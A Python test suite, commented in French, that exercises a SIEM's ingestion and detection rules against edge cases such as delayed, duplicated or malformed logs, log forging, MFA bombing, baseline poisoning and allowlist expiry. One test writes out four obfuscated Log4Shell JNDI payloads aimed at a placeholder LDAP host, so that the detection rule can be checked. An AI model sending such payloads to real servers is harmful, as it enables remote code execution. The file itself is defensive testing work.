"""
Cas délicats : ce qui casse un SIEM en production. Chaque cas a sa propre base et ses propres logs.

    python tests/test_cas_delicats.py [nom_du_cas ...]
"""

from __future__ import annotations

import shutil
import subprocess
import sys
import textwrap
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timedelta, timezone

from test_siem import ROOT, deploy_kql, new_database
from siem_gen import Generator, HOME_IP

NOW = datetime.now(timezone.utc).replace(second=0, microsecond=0)
MIN, HOUR = timedelta(minutes=1), timedelta(hours=1)
CASES = {}


def case(label):
    def register(f):
        CASES[f.__name__] = (label, f)
        return f
    return register


def count(k, kql):
    return k.query(f"{kql} | count")[0]["Count"]


def rules(k):
    return [r["RuleId"] for r in k.query("Alerts | order by RuleId asc | project RuleId")]


def base_history(g, user="carlos.silva", country="MA"):
    """Deux jours d'activité normale d'un compte, avant la fenêtre testée."""
    for h in range(3, 40, 4):
        g.entra_signin(NOW - h * HOUR, user, HOME_IP.get(user, "105.66.7.8"), country)


@case("Logs livrés 45 min en retard : l'attaque est quand même détectée")
def logs_en_retard(k):
    g = Generator(1)
    g.late_brute_force(NOW - 50 * MIN, 45)
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    old = count(k, f"SecurityEvents | where TimeGenerated > datetime({NOW - 16 * MIN:%Y-%m-%dT%H:%M:%SZ})")
    assert old == 0, "les événements devraient être hors de la fenêtre « classique »"
    assert "R01" in rules(k), rules(k)


@case("Doublons du collecteur : 12 échecs livrés deux fois ne font pas une force brute")
def doublons(k):
    g = Generator(2)
    for i in range(12):
        g.ssh(NOW - 5 * MIN + timedelta(seconds=i), "45.155.205.9", "root", False, "web-prod-01")
    k.ingest_bronze(g.rows())
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert count(k, "SecurityEvents") == 24 and rules(k) == [], rules(k)


@case("Pipeline relancé sur le même créneau : aucune alerte en double")
def relance_du_pipeline(k):
    g = Generator(3)
    g.ssh_brute_force(NOW - 14 * MIN)
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    first = count(k, "Alerts")
    k.run_detections(NOW)
    assert first >= 1 and count(k, "Alerts") == first, (first, count(k, "Alerts"))


@case("Injection dans le nom d'utilisateur SSH : la vraie adresse est accusée, pas 8.8.8.8")
def injection_de_log(k):
    g = Generator(4)
    ip = g.log_forging(NOW - 10 * MIN)
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert k.query("Alerts | distinct SrcIpAddr") == [{"SrcIpAddr": ip}]


@case("Attaquant en IPv6 : reconnu comme externe et géolocalisé")
def attaquant_ipv6(k):
    g = Generator(5)
    base_history(g)
    g.device_code_phishing(NOW - 25 * MIN)
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert count(k, 'SecurityEvents | where SrcIpAddr has ":" and is_public_ip(SrcIpAddr) and SrcCountry == "China"') == 1
    assert {"R14", "R15"} <= set(rules(k)), rules(k)


@case("Horloge en avance de 3 h : l'événement reste visible et l'écart est conservé")
def horloge_fausse(k):
    g = Generator(6)
    g.wrong_clock(NOW - 20 * MIN)
    k.ingest_bronze(g.rows())
    r = k.query("SecurityEvents | summarize n=count(), future=countif(TimeGenerated > now()), skew=min(ClockSkewSeconds)")[0]
    assert (r["n"], r["future"]) == (8, 0) and r["skew"] > 10000, r


@case("Changement de format Nginx : rien n'est perdu, le rejeu récupère tout, une seule fois")
def changement_de_format(k):
    g = Generator(7)
    g.incidents = [("nginx_access", NOW - HOUR, NOW, "format")]
    for i in range(40):
        g.nginx(NOW - 30 * MIN + timedelta(seconds=i), "105.66.7.8", f"/page/{i}")
    k.ingest_bronze(g.rows())
    assert (count(k, "SecurityEvents"), count(k, "parse_errors")) == (0, 40)
    replay = f".set-or-append SecurityEvents <| reparse_rejects(datetime({NOW - 2 * HOUR:%Y-%m-%dT%H:%M:%SZ}), datetime({NOW + HOUR:%Y-%m-%dT%H:%M:%SZ}))"
    k.mgmt(replay)
    k.mgmt(replay)
    assert count(k, "SecurityEvents") == 40


@case("Lignes illisibles, JSON tronqué, source inconnue : mises de côté, l'ingestion continue")
def lignes_illisibles(k):
    raws = [("linux_sshd", "???"), ("windows_security", '{"EventID": 46'), ("entra_id", "[]"), ("ai_gateway", "null"),
            ("paloalto", "a,b"), ("nginx_access", ""), ("source_inconnue", "x")]
    k.ingest_bronze([{"CollectedAt": f"{NOW:%Y-%m-%dT%H:%M:%SZ}", "SourceType": s, "Raw": r, "Labels": {}} for s, r in raws])
    got = k.query("parse_errors | summarize n=count(), inconnue=countif(ErrorType == 'unknown_source')")[0]
    assert (got["n"], got["inconnue"], count(k, "SecurityEvents")) == (7, 1, 0), got


@case("Log4Shell camouflé (${lower:j}, ${::-j}, encodage URL) : détecté")
def log4shell_camoufle(k):
    g = Generator(8)
    for i, p in enumerate(["/?q=${jndi:ldap://x/a}", "/?q=${${lower:j}ndi:ldap://x/a}", "/?q=${${::-j}${::-n}di:ldap://x/a}",
                           "/?q=%24%7Bjndi%3Aldap%3A%2F%2Fx%2Fa%7D"]):
        g.nginx(NOW - 5 * MIN + timedelta(seconds=i), f"45.155.205.{10 + i}", p)
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert rules(k).count("R06") == 4, rules(k)


@case("Premier jour sans historique : le code d'appareil n'accuse personne")
def demarrage_a_froid(k):
    g = Generator(9)
    g.entra_signin(NOW - 5 * MIN, "alex.chen", HOME_IP["alex.chen"], "MA", "0", "Azure CLI", "deviceCode")
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert "R14" not in rules(k), rules(k)


@case("Bombardement MFA refusé pendant que la victime travaille chez elle : pas d'alerte R13")
def mfa_refuse(k):
    g = Generator(10)
    for i in range(8):
        g.entra_signin(NOW - 20 * MIN + i * MIN, "priya.sharma", "185.220.101.7", "RU", "500121")
        g.entra_signin(NOW - 20 * MIN + i * MIN, "priya.sharma", HOME_IP["priya.sharma"], "MA")
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert "R13" not in rules(k), rules(k)


@case("Wi-Fi puis 4G dans le même pays : même session, pas de vol de jeton")
def changement_de_reseau(k):
    g = Generator(11)
    for i, ip in enumerate(["105.66.7.8", "196.200.131.10"]):
        g.entra_signin(NOW - 20 * MIN + i * MIN, "alex.chen", ip, "MA", session="s-1")
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert count(k, "SecurityEvents | distinct SrcIpAddr") == 2 and "R15" not in rules(k), rules(k)


@case("Une source muette : une alerte. Toutes muettes : panne de collecte, pas une rafale d'alertes")
def source_muette(k):
    g = Generator(12)
    for i in range(24 * 60):
        t = NOW - 24 * HOUR + i * MIN
        g.nginx(t, "105.66.7.8", "/")
        if t < NOW - HOUR:
            g.win(t, 4634, "srv-dc-01", {"TargetUserName": "alex.chen"})
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert k.query("Alerts | project RuleId, Entity") == [{"RuleId": "R20", "Entity": "windows_security"}], rules(k)
    k.mgmt(".clear table Alerts data")
    k.run_detections(NOW + 3 * HOUR)
    assert rules(k) == [], rules(k)


@case("Référence empoisonnée : le pays de l'attaquant ne devient pas « habituel », sauf faux positif confirmé")
def reference_empoisonnee(k):
    g = Generator(15)
    base_history(g)
    g.entra_signin(NOW - 26 * HOUR, "carlos.silva", "45.155.205.9", "RU")
    k.ingest_bronze(g.rows())
    k.run_detections(NOW - 25.9 * HOUR)
    g = Generator(16)
    g.entra_signin(NOW - 5 * MIN, "carlos.silva", "45.155.205.77", "RU")      # nouvelle IP, même pays
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert rules(k).count("R12") == 2, rules(k)
    k.mgmt('.set-or-append AlertTriage <| Alerts | project AlertId, UpdatedAt = now(), Status = "Closed", Analyst = "a", Verdict = "FalsePositive", Comment = "voyage"')
    left = count(k, f"det_R12(datetime({NOW - HOUR:%Y-%m-%dT%H:%M:%SZ}), datetime({NOW:%Y-%m-%dT%H:%M:%SZ}))")
    assert left == 0, left


@case("Employé signalé pour injection de prompt, puis mot de passe volé : la seconde attaque reste visible")
def alerte_sur_employe_puis_vol(k):
    g = Generator(17)
    base_history(g, "yuki.tanaka", "FR")
    g.prompt_injection(NOW - 3 * HOUR)
    k.ingest_bronze(g.rows())
    k.run_detections(NOW - 2.8 * HOUR)
    g = Generator(18)
    g.ssh(NOW - 5 * MIN, "175.45.176.77", "yuki.tanaka", True, "bastion-01")
    k.ingest_bronze(g.rows())
    k.run_detections(NOW)
    assert {"R12", "R17"} <= set(rules(k)), rules(k)


@case("Exception datée : elle fait taire l'alerte, puis expire toute seule")
def exception_expiree(k):
    g = Generator(13)
    ip = "45.155.205.9"
    for i in range(30):
        g.ssh(NOW - 5 * MIN + timedelta(seconds=i), ip, "root", False, "web-prod-01")
    k.ingest_bronze(g.rows())
    for until, expected in ((NOW + HOUR, 0), (NOW - HOUR, 1)):
        k.mgmt(f'.set-or-replace Allowlist <| datatable(RuleId:string, Entity:string, Reason:string, ExpiresAt:datetime)["R01","{ip}","test",datetime({until:%Y-%m-%dT%H:%M:%SZ})]')
        k.run_detections(NOW + (0 if expected == 0 else 1) * MIN)
        assert rules(k).count("R01") == expected, (expected, rules(k))


@case("Même poste attaqué deux fois : chaque intrusion garde toutes ses étapes")
def deux_intrusions(k):
    g = Generator(15)
    for hours, ip in ((12, "91.240.118.77"), (2, "45.155.205.9")):
        t = NOW - hours * HOUR
        g.win(t, 4624, "ws-hr-03", {"TargetUserName": "sophie.martin", "LogonType": "10", "IpAddress": ip})
        g.win(t + 7 * MIN, 4648, "ws-hr-03", {"SubjectUserName": "sophie.martin", "TargetUserName": "Administrator", "TargetServerName": "srv-ad-01"})
        g.win(t + 9 * MIN, 4720, "ws-hr-03", {"SubjectUserName": "Administrator", "TargetUserName": "svc_updater"})
    k.ingest_bronze(g.rows())
    steps = [(r["Attacker"], r["MinutesAfterEntry"]) for r in k.query("attack_graph(ago(1d), now()) | order by EntryAt asc, MinutesAfterEntry asc")]
    assert steps == [("91.240.118.77", 7), ("91.240.118.77", 9), ("45.155.205.9", 7), ("45.155.205.9", 9)], steps


@case("Mise à jour v1 vers v2 sur une base remplie : aucune donnée perdue")
def mise_a_jour_v1_v2(k):
    db = new_database("cas_mise_a_jour")
    for f in ("01_tables", "02_reference", "03_parsers", "04_detections", "05_gold"):
        db.run_script(subprocess.run(["git", "show", f"v1.0:kql/{f}.kql"], cwd=ROOT, capture_output=True, check=True).stdout.decode("utf-8"))
    g = Generator(14)
    g.baseline(NOW - 2 * HOUR, 1)
    old = [r for r in g.rows() if r["SourceType"] not in ("entra_id", "ai_gateway")]
    db.ingest_bronze(old)
    before = count(db, "SecurityEvents")
    deploy_kql(db)
    db.ingest_bronze([r for r in g.rows() if r["SourceType"] == "entra_id"])
    assert before > 50 and count(db, 'SecurityEvents | where SourceType != "entra_id"') == before
    assert count(db, 'SecurityEvents | where SourceType == "entra_id" and isnotempty(SessionId)') > 0
    db.run_detections(NOW)


def run(name):
    label, test = CASES[name]
    try:
        k = new_database("cas_" + name)
        deploy_kql(k)
        test(k)
        return True, label, ""
    except Exception as e:
        return False, label, repr(e)[:700]


if __name__ == "__main__":
    names = sys.argv[1:] or list(CASES)
    width, results = max(60, shutil.get_terminal_size((160, 40)).columns - 1), []
    with ThreadPoolExecutor(4) as pool:
        for ok, label, detail in pool.map(run, names):       # affiché au fur et à mesure
            results.append((ok, label, detail))
            print(textwrap.fill(f"{'OK   ' if ok else 'ÉCHEC'} {label}", width, initial_indent="  ", subsequent_indent="        "), flush=True)
            if detail:
                print("        " + detail, flush=True)
    print(f"RÉSULTAT : {sum(r[0] for r in results)}/{len(results)} cas délicats")
    raise SystemExit(0 if all(r[0] for r in results) else 1)
